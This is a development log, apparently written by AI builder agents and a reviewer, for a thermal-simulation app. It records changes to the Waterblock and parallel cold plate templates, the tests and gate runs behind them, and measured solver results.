| `--dump-sweep-csv` | `writeCsvFile` (sweep_cli.cpp), `writeExportFileAtomic` | decoded once with `nativeArgToUtf8` (1C.8), then UTF-8 | Confirmed: agrees |
| `--state-dir` | `parseArgs` (wide command line, `CP_UTF8`), `resolveStateDirectory` (document_session.cpp, `pathFromUtf8`) | UTF-8 from the wide command line | Confirmed: agrees; the one flag that takes a character outside the code page |

- No mismatch lies in `window_app.cpp`, `libs/app` or any file this step may not touch: `window_app.cpp` reads only `opts.stateDir` (UTF-8) and calls `stageWindowStartup`; `libs/app`'s writers are UTF-8 by contract and are now fed decoded paths. Nothing is recorded for another step.
- Stated limit, not fixed: a character outside the active code page is lost when the token is converted to CP_ACP in `parseWindowsCommandLine`, before any consumer sees it. That stays unsupported for every flag but `--state-dir`.
- Tests added to `cryostudio::window_staging` (window_staging_test.cpp): on POSIX, `--open` with a UTF-8 file name `café-设计` (the argument passes through unchanged), the notice naming the path as given, `openStartupDesign` directly, and `--open --mesh` with a non-ASCII STL name giving that mesh name; a missing path failing with `open: cannot open design file: <path as given>` and the same from `openStartupDesign`; under `#ifdef _WIN32`, a case that picks U+00E9, U+4E2D or U+044F with `WideCharToMultiByte(CP_ACP, WC_NO_BEST_FIT_CHARS, ...)`, creates the file through the wide API and opens it by its ANSI bytes (prints a SKIP line when none maps), and an undecodable or missing ANSI path failing by name.
- Commands: `cmake --preset dev-linux-gcc ...`; `ninja -C native/build/dev-linux-gcc -j 8`; `ctest -R 'cryostudio::(window_staging|window_startup|cli_options|export_write|plate_import)'` gave `100% tests passed, 0 tests failed out of 5`. Gates on the committed tree: `gates.sh ... native` gave `100% tests passed, 0 tests failed out of 275` and `native ctest gate PASSED`; `wincross.sh` gave `wincross compile check PASSED`. Web gate not run: nothing under src/, validation/, scripts/ or the package files changed.
- docs/RELEASE-NOTES.md: one line under Unreleased.
- Not verified: every `_WIN32` branch only compiles here (`nativeArgToUtf8`, the Windows test cases); opening a real non-ASCII path needs the Windows machine. The Windows test builds its ANSI path from `fs::temp_directory_path().string()`, which assumes the temp directory itself is ASCII or in the code page.

### Wave 25 merged (2026-11-24, Linux aarch64)

1D.8 (PR #164) and 1C.8 (PR #165) merged into the integration branch at `3b5be08f`. Gates on that tree: native `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. The web gate was not run (ruling 47): nothing under `src/`, `validation/`, `scripts/` or the package files changed.

[F] ran `native/build/dev-linux-gcc/apps/cryostudio/cryostudio_e16_defaults_test <preset>` on the 1D.8 branch at `63ecdcce`, one preset per run, apart from the implementer and the reviewer:

| Template | Resolution | Levels | Cells | Time | Plate peak | Source peak |
|---|---|---|---|---|---|---|
| `ln2-pot` | TargetMet | 5 | 14236 | 6.7 s | 86.2807 K | 86.4588 K |
| `dry-ice-pot` | TargetMet | 3 | 6364 | 3.1 s | 246.1717 K | 246.2679 K |
| `novec-immersion` | TargetMet | 4 | 5164 | 1.9 s | 335.3564 K | 335.5345 K |
| `water-vacuum-bath` | TargetMet | 5 | 15496 | 8.6 s | 321.8735 K | 322.0515 K |

Plate peak of `ln2-pot` per level: 85.148, 85.751, 86.099, 86.2807 and 86.2807 K. The last level does not move it; ruling 52 gives [F]'s reading of that, which is an inference.

The owner answered the two questions of ruling 51 on 2026-11-24 (quoted in ruling 52): the Waterblock and `cold-plate-parallel` become Uniform templates, which is step 1D.9, and the 404a stays listed with its warning.

Not verified: anything on Windows; anything seen in a window.

### Wave 27 merged (2026-11-24, Linux aarch64)

1A.7 (PR #166) merged into the integration branch at `f8b3adf9`. Gates on that tree: native `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. The web gate was not run (ruling 47): nothing under `src/`, `validation/`, `scripts/` or the package files changed. Ruling 54 accepts the step. Not verified: anything on Windows; the Windows-only case of `cryostudio::window_staging` has not run.

### 1D.9 — The Waterblock and the parallel cold plate become Uniform templates (2026-11-24, branch `agent/e17/1d.9-uniform-templates`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane1`, preset `dev-linux-gcc`, from `agent/e17-e18-integration`. Code commit `f2c390f0`; the commit after it changes only docs (this entry, the release note, the E16 and E18 amendments and the E17-F1 row).

What was built.
- `nativePlateTemplateCreationMethod` (`app_state.cpp`): `waterblock` and `cold-plate-parallel` join the Uniform branch, with no adaptive policy and each with its own notice. The former line that gave both a 0.5 mm Adaptive minimum cell is gone. A capability issue still wins over both, as before.
- `loadPlateDesignPreset`: under `NativeQualifiedDefaults`, a Uniform Waterblock gets `voxelSize` 0.25 mm (`kWaterblockTemplateVoxelSize`), set before the F10 void-classification guard, which then checks the cavity at that size and passes. `createColdPlate` already sets 0.5 mm (`kMinGeneratedWall`) for any Uniform method, so the parallel plate needed no change there.
- The notices, in full. Waterblock: "This new waterblock uses Uniform/manual at 0.25 mm. Its peak temperature was measured about 0.2 K below a run at half the voxel size (0.125 mm), and the finer run is not the limit either. A Uniform run has no Resolution check, so no resolution warning appears and the result carries no evidence of its own accuracy. Adaptive did not reach its 0.2 K target on this plate within the default budgets." Parallel plate: the same with "parallel cold plate", 0.5 mm, "about 0.15 K" and 0.25 mm. Plate Lab shows the notice under **Discretization** while the mode is Uniform (`controls_panel.cpp`, unchanged).
- What the mode switch seeds. `applyPlateDiscretizationMode` (`plate_panel_model.cpp`, unchanged) gives a design with no adaptive policy the default `AdaptiveDiscretizationPolicy{}` when the user picks Adaptive: minimum cell 0.25 mm, maximum 4 mm, 600,000 cells, 4 passes, 0.2 K. So Adaptive stays available for both templates exactly as for any Uniform design, but it starts at 0.25 mm and not at the former 0.5 mm template policy. On the Waterblock that policy stops on the request budget with `E16_RESOURCE_LIMIT` (ruling 48 measured 56220 cells; not re-run here).
- `app_state.hpp`: one doc comment (on `createColdPlate`) corrected; E17-F1 row added.

Tests (each changed check was run against the code without its change).
- `app::app_state`: the Waterblock leaves the Adaptive preset loop and gets its own block: Uniform, no adaptive policy, `voxelSize` 0.25 mm whatever the state held (0.003 before the load), no refusal, the notice's four statements, and the authored JSON `{"version":1,"mode":"uniform"}` with `voxelSize` 0.00025. The "Balanced policy survives reopen" check now sets the former policy explicitly on a Waterblock and reopens it (a saved design keeps its own discretization). On the code without the change: `FAIL: the Waterblock template is created Uniform at 0.25 mm and its one cavity classifies — 0.003000`, and the notice and JSON checks fail (the JSON was `{"adaptive":{...,"minCellSize":0.0005,...},"mode":"adaptive","version":1}`).
- `app::cold_plate_state`: "create parallel" now expects Uniform at 0.5 mm with no adaptive policy, the notice's four statements, the JSON `{"version":1,"mode":"uniform"}` and no refusal. On the code without the change the three new checks fail.
- `cryostudio::e16_defaults`: two cases added, `cold-plate-parallel` (created through `createColdPlate`) and `waterblock-explicit-adaptive` (the Waterblock with the former policy, minimum cell 0.5 mm and 4 passes, set on the state). The two Uniform templates must be Uniform at their voxel size with no adaptive policy and no cap override, their result must be a Uniform field (a lattice and no Adaptive field), `ok`, with no error and neither `E16_RESOLUTION_UNMET` nor `E16_RESOURCE_LIMIT`, channels converged and energy defect at most 1e-3. 1D test 7 (duty within 0.4 W of 200 W, total power exactly 200 W, exit rise 2.3923 K within 0.02 K) now runs on the Uniform default run, and fails with a named message if the template has no channels, the result has no channels block, or the result is not a Uniform field. The explicit case keeps the checks the template had: channels converged, transfer defect and energy defect at most 1e-3, and it fails by name if it lacks channels or the Adaptive field. On the code without the change: `waterblock: missing actual authored Uniform template method (voxel 0.00025 m, no adaptive policy, default cell caps)` and the same for `cold-plate-parallel`, exit 1 each; `waterblock-explicit-adaptive` passes on both trees, as an unchanged case should.
- `cryostudio::solver_thread` (2B.5, spec 2B test 8): the Adaptive prepare verdict now sets the former policy on the Waterblock explicitly. Without that edit, on the new code, it fails (`FAIL: 2B.5: the Adaptive Waterblock preset assembles an Adaptive input with channels` and the four checks after it). With it, it passes on both trees.
- `cryostudio::help_docs` passes on the rewritten guide (under 900 words; every bold span a literal).

Measured with the built code (commit `f2c390f0`'s source, a scratch probe outside the repo linked against this build tree, one process per run through `SolverThread::submitPlateAuto`, load average 5 to 16, CPU conduction engine, so times are upper bounds). The source mean and peak of a Uniform run were read by giving the source a contact resistance of 0 in the probe, which makes the engine publish its readout over the source's base cells and does not change the field (plate peak identical to all printed digits); for a Uniform run they are the mean and the maximum of the base cells under the source, and for Adaptive the mean and largest surface trace. The `e16_defaults` harness printed the same plate peak, voxel count and exit values for the two templates as created.

Waterblock (200 W, one source):

| Run | Time | Solid voxels or cells | Plate peak | Source mean | Source peak | Mixed exit | Duty | Warnings |
|---|---|---|---|---|---|---|---|---|
| Template as created: Uniform 0.25 mm | 2.1 to 2.2 s | 542,720 (grid 240 x 80 x 32) | 364.747535 K | 357.915537 K | 364.747535 K | 302.392337 K | 199.999146 W | none |
| Half the voxel size: Uniform 0.125 mm (caps raised for this run only: solid 6,000,000, total 8,000,000) | 20.4 s | 4,341,760 | 364.957996 K | 358.128769 K | 364.957996 K | 302.392337 K | 199.999120 W | none |
| Former Adaptive default (minimum cell 0.5 mm, 4 passes) | 28.0 s (29.0 s in the harness) | 23,670 cells, 3 levels | 364.124048 K | 358.364362 K | 365.192424 K | 302.392337 K | 200.000000 W | `E16_RESOLUTION_UNMET` |

Also Uniform 0.5 mm: 364.104945 K in 0.2 s with 67,840 solid voxels. The template's peak is 0.210 K below the 0.125 mm run (rounded to 0.05 K: 0.2 K, as the notice says; the investigation's 0.21 K); the former Adaptive default is 0.834 K below it. Exit rise in the harness: `exitRiseK=2.39233672080172` (`mixedExitT=302.392336720802`, `duty=199.999145829719`, `totalPower=200`), against 2.3923367888969 on Adaptive: inside the pin 2.3923 ± 0.02 K, which is unchanged. At 40 g/s the Uniform template gives a mixed exit of 301.196122 K (28.05 °C) and a plate peak of 345.819 K, so the guide's "about 28.0 °C" and "T max falls" hold. Caps: 542,720 solid voxels is 9.5% under the default solid cap of 600,000 (outside the 5% stop rule) and the 614,400-cell grid is far under the total cap of 2,500,000; no cap warned or refused.

Extrapolation (an inference, not a measurement, and not in the notice). The three Uniform peaks at 0.5, 0.25 and 0.125 mm rise by 0.64259 and 0.21046 K, same sign, ratio `r = 0.3275`, apparent order `p = \log_2(1/r) = 1.61`. Geometric extrapolation `T_\infty = T_{0.125} + \Delta_2\,r/(1-r)` gives about 365.06 K. On that reading the template's 364.75 K is about 0.31 K below the limit and the 0.125 mm run about 0.10 K below it. Three points fix the ratio exactly, so nothing here tests that the sequence is in its asymptotic range.

Parallel cold plate (`createColdPlate(Parallel)` on a fresh state, so it keeps the fresh state's 30 x 30 mm 400 W "die", decision 2 of the 2A.3 entry):

| Run | Time | Solid voxels or cells | Plate peak | Source mean | Source peak | Mixed exit | Duty | Warnings |
|---|---|---|---|---|---|---|---|---|
| Template as created: Uniform 0.5 mm | 2.4 to 2.6 s | 312,320 (grid 160 x 120 x 20) | 343.932052 K | 338.800739 K | 343.932052 K | 304.784980 K | 400.000008 W | none |
| Half the voxel size: Uniform 0.25 mm (caps raised for this run only: solid and total 4,000,000) | 23.3 s | 2,498,560 | 344.075374 K | 338.982165 K | 344.075374 K | 304.784980 K | 400.000011 W | none |
| Former Adaptive default (minimum cell 0.5 mm, 4 passes) | 109.2 s | 53,474 cells, 2 levels | 343.183307 K | 338.518079 K | 343.753108 K | 304.784981 K | 400.000000 W | `E16_RESOURCE_LIMIT` (request budget) |

The template's peak is 0.143 K below the 0.25 mm run (rounded: 0.15 K, as the notice says; the investigation's 0.143 K); the former Adaptive default is 0.892 K below it. Every figure in both tables equals the investigation's (ruling 51 (e) and (f)) to the digits it printed.

Result pins. No test that pins a result of a run from these templates failed: the whole battery passed with no pin moved. The only result pin on these runs is the exit rise of 1D test 7, which holds (above). No hash, fingerprint or byte golden was touched.

The 404a exception. `thermetery-2hp-404a-14900k` is unchanged in code. In the harness its first run still ends `resolution=2` (BudgetExhausted) with "Physical refinement request budget exhausted", 3 levels and 36,262 cells in 20.3 s. The release note states the exception; the guide and the README do not describe templates one by one, so they are not changed for it.

Docs. `docs/user/getting-started.md` lines 27 and 43: **Discretization** shows **Uniform/manual**, **Voxel size** 0.25 mm; no **Resolution check** row appears, and the note puts the peak about 0.2 K below a finer run. The guide's other Waterblock numbers (exit about 29.2 °C, duty 200 W within 0.4 W, about 28.0 °C at 40 g/s) hold on the Uniform run. Neither the guide nor the README names the parallel plate's discretization. Release note under Unreleased; dated amendments appended to `e16-transient-coupled-qualification.md` (after the 1D.8 note on the defaults) and to the 2A.3 entry of `e18-plate-authoring-status.md` (E18 ruling 50 already records the spec difference; the spec is not edited).

Commands.
- `ninja -C native/build/dev-linux-gcc -j 8`; `ctest --test-dir native/build/dev-linux-gcc -R 'app::(app_state|cold_plate_state)$'`, `-R help_docs`, `-R 'cryostudio::solver_thread$'`; `native/build/dev-linux-gcc/apps/cryostudio/cryostudio_e16_defaults_test` (all eight cases `qualified=1`, exit 0, 1 min 15 s).
- Gates on the committed tree `f2c390f0`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` gave `100% tests passed, 0 tests failed out of 275` and `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-222759.log`; `cryostudio::e16_defaults` 76.38 s); `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` gave `wincross compile check PASSED`. The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Found, not changed (outside this step's files). Plate Lab shows the warning "Voxels under 0.5 mm can make the solve very slow." under **Voxel size** whenever the size is under 0.5 mm (`controls_panel.cpp`), so a new Waterblock now shows it at 0.25 mm although its solve takes about 2 s here. It is not a resolution warning and not a run result, but the user sees it on the template's defaults. Whether that text should change is for [F] or the owner.

Not verified: nothing ran on Windows (the change has no `_WIN32` code; the cross build compiled it). The GPU path of a Uniform run is not exercised here: the app's default conduction engine is the CPU one, and these templates take the Vulkan f64 engine on Windows only when the user ticks **GPU (Vulkan f64)** under **Conduction engine** (and then only on a float64-capable device); nobody has timed either template there, on either engine. Nobody has read the notice in a window. A Uniform run carries no resolution evidence of its own: the accuracy in the notice comes from the measurement above, on this machine, for the template's defaults only, and does not follow the design when the user edits it.

Addition, 2026-11-24 (second part of 1D.9, commit `28f3352e`). [F] read the first part and found that a Waterblock created from the template still opened Plate Lab with two cautions on its own defaults, against the owner's rule of ruling 48. Both findings were checked before anything was built, and both are true.
- Finding 1, true by reading. `controls_panel.cpp` showed `warnText("Voxels under 0.5 mm can make the solve very slow.")` whenever the voxel size was under 0.5 mm, whatever the plate, so the Waterblock at 0.25 mm showed it. The comment above the field says resolution is hardware and workload policy, governed by the engine's validation and the authored caps.
- Finding 2, true by measurement. `estimateGridCells` for the Waterblock at 0.25 mm gives the box 240 x 80 x 32 = 614,400 cells, over the default solid cap of 600,000, so the grid line read "grid ≈ 614 k cells — may exceed the solid-cell solver cap". The run counts 542,720 solid voxels (`cryostudio_e16_defaults_test waterblock`: `grid=240x80x32 solidVoxels=542720`, 2.09 s, maximum resident set 120 MB by `/usr/bin/time -v`).

What was built.
- A. The fixed 0.5 mm caution is removed from the Voxel size block; "Voxel size must be greater than 0 mm." stays, and the grid line and its cap note are the user's information on cost. `git grep` for the text finds it nowhere else in `native/`, `docs/user` or a manifest. It remains in the frozen web app (`src/ui/platelab/ControlsPanel.tsx:747`), which is not touched, and in the first part's evidence above, which is not rewritten.
- B. `kWaterblockTemplateMaxSolidCells = 1'200'000`, next to `kWaterblockTemplateVoxelSize` in `app_state.cpp`, and `plate.maxSolidCells` is set beside the voxel size in `loadPlateDesignPreset` when the Waterblock is created Uniform. The reason is in the comment: D-V4-7 (`docs/PLAN-v0.4-batch.md`) records the 600,000 default as a web-era latency guard and not a correctness limit; the measured run at 542,720 solid voxels takes about 2 s; at the default cap the template sat 10% under it and its own grid note warned. How the cap is kept, from the code: `plateSectionToOjson` writes `maxSolidCells` present iff set, so it is saved and it is in the plate section of the document key; `copyPlateAuthoring` copies it, so it is in the undo snapshot; `loadDesign` assigns it from the file, absent included. No other template and no default changes: `MAX_SOLID_CELLS`, `MAX_TOTAL_CELLS`, the engine and the voxel advisor are untouched. No pinned hash, fingerprint or byte golden moved (the battery passed with no pin changed).
- C. A new case in `cryostudio::plate_panel_model`: every plate design preset, created as the Geometry panel creates it (`NativeQualifiedDefaults`), and both cold plate patterns (`createColdPlate`), when Uniform, show no cap note for `estimateGridCells` at the authored voxel size against the active caps. Six templates are Uniform as created; the test prints each: `waterblock` 0.25 mm, 614,400 cells, caps 2,500,000 and 1,200,000; `tec-cold-plate` 1 mm, 38,400; `sco2-block` 1 mm, 9,600; `thermetery-2hp-404a-14900k-jet` 1 mm, 28,800; `cold-plate-parallel` 0.5 mm, 384,000; `cold-plate-serpentine` 0.5 mm, 384,000 (the last five at the default caps); no cap note on any. The same case calls `voxelAdvisorCard` on the Waterblock and the parallel plate as created: both return `visible=0`, with an empty question and no cap line, so the advisor offers no other voxel size; the test holds that.
- D. The comment in `e16_defaults_test.cpp` now says the 0.5 mm Adaptive policy belongs only to `waterblock-explicit-adaptive`; the include comment in `solver_thread_test.cpp` says "the Waterblock preset with an explicit Adaptive policy"; the release note says the 2 to 3 s is on the Linux aarch64 build machine. `docs/user/getting-started.md` line 43 is left as it is: `cryostudio::help_docs` counts the guide at 898 words against a limit of under 900 (measured by appending 500 words to a scratch copy in place, which the test reported as 1,398, then restoring the file), so the 8 words "and the finer run is not the limit either" do not fit. The guide says nothing about the cap.
- E. The release note of this step gains the Solid cell cap of 1,200,000 and the removal of the caution.

Tests, and how each was shown to fail without its change (the authored-cap line commented out, the tree rebuilt, then restored with `git checkout`).
- `app::app_state`: the Waterblock template authors `maxSolidCells` 1,200,000 and no total cap, in the state, the JSON and the solver input; the design saved from it reloads with the cap, re-serializes to the same bytes and reads clean; removing the cap is a plate edit that reads modified, and undo restores it and reads clean; `ln2-pot` as created authors no cap. Without the change the five Waterblock checks fail (`FAIL: the Waterblock template authors maxSolidCells 1,200,000 and no total-cell cap — null` and the four after it).
- `cryostudio::e16_defaults`: the `waterblock` case now requires `maxSolidCells` 1,200,000 (the parallel plate still none); a new case `waterblock-default-solid-cap`, beside it, removes the override and runs the template at the default 600,000: accepted, no `E16_RESOLUTION_UNMET` or `E16_RESOURCE_LIMIT`, `grid=240x80x32 solidVoxels=542720`, 2.2 s. The explicit Adaptive case clears the cap too, so it runs exactly as the former template did (`ok=1`, 28.9 s, resolution 2, as before). Without the change, `waterblock` fails ("missing actual authored Uniform template method … solid-cell cap 1200000") and the default-cap case fails ("does not author the 1,200,000 solid-cell cap to remove"). The default-cap case guards a property and does not fail when the cap is absent by design; to show it catches a refusal, its cap was set to 500,000 in a scratch edit: it failed with `TOO_MANY_SOLID_CELLS` ("refused or warned (ok=0, error=Too many solid voxels …)"), then the file was restored.
- `cryostudio::plate_panel_model`: without the change it fails with `FAIL: 1D.9: the Uniform template waterblock as created shows no cap note ( — may exceed the solid-cell solver cap)`.
- Item A has no test: the caution was decided inline in the draw code, no panel-model function computes it, and nobody can see the window here. The removal is shown by the diff and by `git grep`.

Audit (item C), by reading `drawPlateSimPanel` in `controls_panel.cpp`, which is the Plate sim card, with its discretization section. Every `warnText` or offer card there that depends on the authored state alone, for the Waterblock (`WB`) and the parallel plate (`PP`) as created:
- `jetFromCycleDriveNote` (Jet impingement): only for a flooded pool with a jet array. WB no, PP no. Computed by a panel-model function.
- `jetFootprintNote` (Jet impingement): same gate. WB no, PP no. Panel-model function.
- `bathPressureFloorNote` (Pool pressure): only for a bath with a nucleate-pool family. WB no, PP no. Panel-model function.
- "No interior cavity seal set …": only for a bath without a seal. WB no, PP no. Decided inline.
- `discretization.notice` from `plateDiscretizationPresentation`: present only for an invalid policy or Adaptive; a valid Uniform spec has none. WB no, PP no. Panel-model function.
- "Voxel size must be greater than 0 mm.": only for a size that is not finite and positive. WB no (0.25 mm), PP no (0.5 mm). Decided inline.
- "Voxels under 0.5 mm can make the solve very slow.": removed by this step. Before it: WB yes, PP no. Was decided inline.
- The cap note on the grid line (`gridCellCapNote` on `estimateGridCells`): WB no since this step (614,400 against the authored 1,200,000; yes before it), PP no (384,000 against 600,000). Panel-model functions, held by the new test.
- The voxel advisor's offer card and its cap line (`voxelAdvisorCard`): WB no, PP no (`visible=0`). Panel-model function, held by the new test.
- "Label a heat source to designate it as the solve-for source.": only when Solve for power is enabled, which no template enables. WB no, PP no. Decided inline.
The creation notice (`hintText`) is not a caution and stays. The sibling Refrigerant channels card (`drawChannelsCard`) is outside this audit.

Found, not changed (outside this step's files). The tooltip of **New cold plate** in `geometry_panel.cpp` still says "Parallel bores solve on Adaptive; a serpentine on Uniform.", which is false since the first part of this step. Also, `loadPlateDesignPreset` never resets the cell caps, as before this step: a preset loaded after a Waterblock keeps the 1,200,000 cap (a cap only raises a limit, so it adds no caution), as it already kept any cap the user had set.

Measured, as an aside (a scratch edit, restored): the Waterblock at 0.195 mm, inside the new cap, gives `grid=308x103x42 solidVoxels=1143982`, accepted, 3.1 s wall and 170 MB maximum resident set (`/usr/bin/time -v` around `cryostudio_e16_defaults_test waterblock`, CPU conduction engine, shared machine). That is one point near 1,200,000 solid voxels on this machine only.

Commands.
- `ninja -C native/build/dev-linux-gcc -j 8`; `native/build/dev-linux-gcc/apps/cryostudio/cryostudio_plate_panel_model_test` (`plate_panel_model_test: ok`); `native/build/dev-linux-gcc/libs/app/app_app_state_test` (exit 0, no `FAIL`); `cryostudio_e16_defaults_test waterblock`, `waterblock-default-solid-cap`, `cold-plate-parallel`, `waterblock-explicit-adaptive` (each exit 0).
- Gates on the committed tree `28f3352e`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` gave `100% tests passed, 0 tests failed out of 275` and `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261124-224552.log`; `cryostudio::e16_defaults` 78.33 s, `cryostudio::plate_panel_model`, `app::app_state`, `cryostudio::help_docs` and `cryostudio::solver_thread` passed); `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` gave `wincross compile check PASSED` (log `.gate-logs/wincross-20261124-224734.log`). The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: nobody saw the window, so that Plate Lab now shows neither caution on a new Waterblock is read from the code and the panel-model test, not seen. The time and memory of a run near 1,200,000 solid voxels were measured once, as above, on this machine and on the CPU engine only; not on the GPU engine and not on Windows. Nothing ran on Windows; the change has no `_WIN32` code and the cross build compiled it.

Addition, 2026-11-24 (third part of 1D.9, E17 ruling 55, commit `ef3b0bc4`). [F] found on the reviewed branch that `loadPlateDesignPreset` set the voxel size and the solid-cell cap only for the Waterblock and that nothing reset them, so a template created after a Waterblock in the same session inherited 0.25 mm and the cap of 1,200,000. A first builder confirmed it without a solve, at the voxelizer's cap gate on the state as created (numbers as recorded in ruling 55): `tec-cold-plate` then had a box of 2,457,600 cells and 1,554,432 solid voxels and was refused with "Too many solid voxels"; `thermetery-2hp-404a-14900k-jet` had 1,843,200 and 1,484,800 and was refused the same way; `dry-ice-pot`, created Adaptive, had a box of 3,686,400 cells, over the total cap, so it would be refused once switched to Uniform. That builder built most of the change and stopped on the existing `app::app_state` test below; [F] decided the stop as ruling 55, and this part finishes from that held patch.

The rule (ruling 55). Under `PlateCreationPolicy::NativeQualifiedDefaults` a template creation sets the voxel size and both cell caps every time, also for a template created Adaptive: `loadPlateDesignPreset` sets the fresh size (`kFreshPlateVoxelSize`, read from `PlateLabState{}.voxelSize`, 1 mm) and clears `maxSolidCells` and `maxTotalCells` before the void-classification guard, and then the Waterblock created Uniform authors its 0.25 mm and 1,200,000; `createColdPlate` sets 0.5 mm (`kMinGeneratedWall`) whatever the mode and clears both caps. `LegacyUniform`, Regenerate, Apply, an STL import and `loadDesign` do not change.

The changed clause of an existing test. In `app::app_state`, the loop over `ln2-pot`, `dry-ice-pot`, `novec-immersion`, `water-vacuum-bath` and `thermetery-2hp-404a-14900k` (message "qualified new preset authors Adaptive without using retained Uniform voxel classification", from `2268d3cf`) asserted `preset.plate.voxelSize==.003` after a retained 3 mm. That clause now asserts the fresh voxel size, with one comment line naming E17 ruling 55; the retained 3 mm set before the creation stays, since it is what shows that a retained size does not decide the classification, and every other clause is unchanged. Why: by ruling 55 the creation no longer keeps a retained size. No other existing assertion changed and no other existing test failed.

Tests.
- `cryostudio::plate_panel_model`, new case: all 121 ordered pairs over the 9 plate design presets and both cold plate patterns; each second template created after the first is compared with the same template created on a fresh `AppState`. Asserted equal: `voxelSize`, `maxSolidCells`, `maxTotalCells`, the discretization (mode, and the serialized policy), the cap note as the Voxel size block computes it, and the creation notice wherever the serialized `load` equals a fresh one. Output: `1D.9 ruling 55: 121 ordered pairs, 41 with an identical serialized plate section`.
- The carried fields it prints, not fixed (older than this step, recorded in ruling 55 for the owner): 80 pairs differ from a fresh creation in their plate section, by `channels` (76 pairs), `load` (18), `floodLevel` (18), `floodVaporH` (18) and `jet` (2). In 2 pairs the carried load changes the creation notice: `tec-cold-plate then cold-plate-parallel` and `tec-cold-plate then cold-plate-serpentine` print "This new template uses Uniform/manual: Adaptive TEC operation is not qualified. Select Uniform/manual explicitly.".
- Without the fix (a scratch revert of `app_state.cpp` to `6c0ca10f`, rebuilt, then restored and rebuilt) the pair test fails with `41 failure(s)`: 24 on `voxelSize`, 10 on `maxSolidCells`, 7 on the cap note, for example `FAIL: 1D.9 ruling 55: waterblock then tec-cold-plate: voxelSize 0.000250 equals a fresh 0.001000` and `FAIL: 1D.9 ruling 55: waterblock then tec-cold-plate: the cap note [ — may exceed the solid-cell solver cap] equals a fresh one []`; `app::app_state` fails too.
- `app::app_state`, new checks: the TEC cold plate template and a new parallel cold plate, each created after the Waterblock inside a plate edit, author their own voxel size and no cap; one undo restores 0.25 mm, the 1,200,000 cap and the Waterblock's bytes with nothing left to undo; redo authors them again. A `LegacyUniform` preset load keeps a voxel size of 0.7 mm and caps of 900,000 and 2,000,000.
- The 1D.9 case of `plate_panel_model` tracks the serpentine plate by name, as the Waterblock and the parallel plate are, and its message says each is created Uniform and checked for a cap note (the count of Uniform templates is no longer pinned).

Also: the **New cold plate** tooltip in `geometry_panel.cpp` now ends "Both patterns solve on Uniform." (no test or guide quoted the old text: `grep -rn` over `native` and `docs/user`); the 1D.9 note in `docs/RELEASE-NOTES.md` is rewrapped with no change of wording and gains one sentence on the rule. No pinned hash, fingerprint, golden or document key changed.

Commands.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::app_state$|plate_panel_model|document_revision|e16_defaults'`: `100% tests passed, 0 tests failed out of 4`.
- Gates on the committed tree `ef3b0bc4`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native` gave `100% tests passed, 0 tests failed out of 275` and `native ctest gate PASSED`; `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1` gave `wincross compile check PASSED`. The web gate was not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified: nobody saw the Plate Lab window on this machine, so the tooltip and the panel after a second template are read from the code and the panel-model test. No solve ran in the pair test; that a carried field changes no run is [F]'s inference in ruling 55, not a result here.

### Wave 26 merged (2026-11-24, Linux aarch64)

1D.9 (PR #167) merged into the integration branch at `dd733ee5`, in three parts (rulings 52, 53 (a) and 55). Gates on that tree: native `100% tests passed, 0 tests failed out of 275`, `native ctest gate PASSED`; wincross `wincross compile check PASSED`. The web gate was not run (ruling 47): nothing under `src/`, `validation/`, `scripts/` or the package files changed. Ruling 56 accepts the step.

[F] ran the built tests on the final branch (`13515d52`), apart from the builders and the reviewers:

| Run | Result |
|---|---|
| `cryostudio_e16_defaults_test waterblock` | Uniform 0.25 mm, grid 240 x 80 x 32, 542,720 solid voxels, peak 364.7475 K, exit rise 2.39233672 K, 2.1 s |
| `cryostudio_e16_defaults_test waterblock-default-solid-cap` | the same peak and voxel count with the default cap of 600,000 (run on `6c0ca10f`) |
| `cryostudio_e16_defaults_test cold-plate-parallel` | Uniform 0.5 mm, grid 160 x 120 x 20, 312,320 solid voxels, peak 343.9321 K, 2.3 s |
| `cryostudio_plate_panel_model_test` | no cap note on any of the six templates created Uniform; `1D.9 ruling 55: 121 ordered pairs, 41 with an identical serialized plate section` |

Under other load on the machine the two template runs took 4.4 s and 3.7 s. [F] applied the three notes of the last review in `13515d52` and re-ran `app::app_state`, `cryostudio::plate_panel_model`, `cryostudio::help_docs` and `cryostudio::e16_defaults`: `100% tests passed, 0 tests failed out of 4`.

Not verified: the Plate Lab window; anything on Windows; the GPU engine at these sizes.

### The 404a request budget, measured (2026-11-25, Linux aarch64; nothing merged)

Ruling 57 has the reading. Template `thermetery-2hp-404a-14900k`, CPU engine, scratch branch `scratch/404a-budget` (two commits on the integration tip `ec473d3b`, not pushed; with none of its switches set its output equals the base tree). One agent measured, a second re-ran seven cases and they agree; the three rows marked [F] were run by [F], once each. Times are upper bounds: the machine's load average was 9 to 27.

| Configuration | Ends | Finest level built | Cells | Requests | Time | Memory | Plate peak | Source mean | Source peak |
|---|---|---|---|---|---|---|---|---|---|
| As created (Adaptive, floor 0.25 mm, 4 passes, budget 8,192) | `E16_RESOURCE_LIMIT` | 0.5 mm | 36,262 | 10,196 wanted | 20 s | 270 MB | 268.390 K | 262.200 K | 268.953 K |
| The three limits raised (4, 16 and 64 times: identical) | `E16_RESOLUTION_UNMET` | 0.25 mm | 73,950 | 13,904 | 61 to 67 s | 556 MB | 268.4645 K | 262.0706 K | 268.7460 K |
